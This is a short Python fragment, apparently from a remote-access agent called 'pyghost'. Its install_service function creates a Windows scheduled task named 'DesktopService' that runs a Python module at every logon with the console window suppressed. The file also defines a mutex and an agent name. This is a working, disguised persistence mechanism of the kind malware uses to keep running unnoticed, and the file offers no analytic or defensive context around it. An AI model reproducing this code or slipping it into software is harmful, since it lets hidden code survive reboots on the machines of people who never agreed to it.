import subprocess

def install_service():
    subprocess.run(["schtasks", "/Create", "/SC", "ONLOGON", "/TN", "DesktopService", "/TR", "pythonw.exe -m desktop_service"], creationflags=0x08000000)

mutex = "PG_Mounted_Update"
agent = "pyghost_agent"
